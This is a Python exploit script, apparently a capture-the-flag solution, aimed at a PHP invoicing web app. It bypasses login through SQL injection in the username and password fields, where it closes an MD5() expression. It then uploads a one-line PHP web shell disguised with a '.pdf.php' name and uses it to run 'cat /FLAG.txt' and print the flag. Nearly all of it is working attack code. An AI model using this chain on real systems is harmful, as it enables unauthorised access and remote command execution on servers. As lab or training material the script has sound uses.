import sys, re, json, uuid, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
def req(p, data=None, headers={}):
    r = urllib.request.Request(base + p, data, headers)
    return op.open(r).read().decode(errors='replace')
def login(user, pw):
    return json.loads(req('/index.php', urllib.parse.urlencode({'username': user, 'password': pw, 'submit': 'submit'}).encode()))['response']
# Boolean oracle on username: "username" vs "password" response. Find an existing user via SQLi.
assert login("' OR 1=1-- -", 'x') == 'password'
# The password lands unescaped in MD5('$password'): close the expression and make the WHERE true.
assert login("' OR 1=1-- -", "x'))) OR 1=1-- -") == 'Success'
# Upload: only checks that '.pdf' appears in the filename
name = 'inv%s.pdf.php' % uuid.uuid4().hex[:8]
b = uuid.uuid4().hex
body = ('--%s\r\nContent-Disposition: form-data; name="invoice"; filename="%s"\r\nContent-Type: application/pdf\r\n\r\n'
        '<?php system($_GET["c"]); ?>\r\n--%s--\r\n' % (b, name, b)).encode()
print(req('/upload.php', body, {'Content-Type': 'multipart/form-data; boundary=' + b})[-120:], file=sys.stderr)
out = req('/uploaded_invoices/%s?c=%s' % (name, urllib.parse.quote('cat /FLAG.txt')))
m = re.search(r'FLAG\{[^}]+\}', out)
if not m: print(out); sys.exit(1)
print(m.group(0))
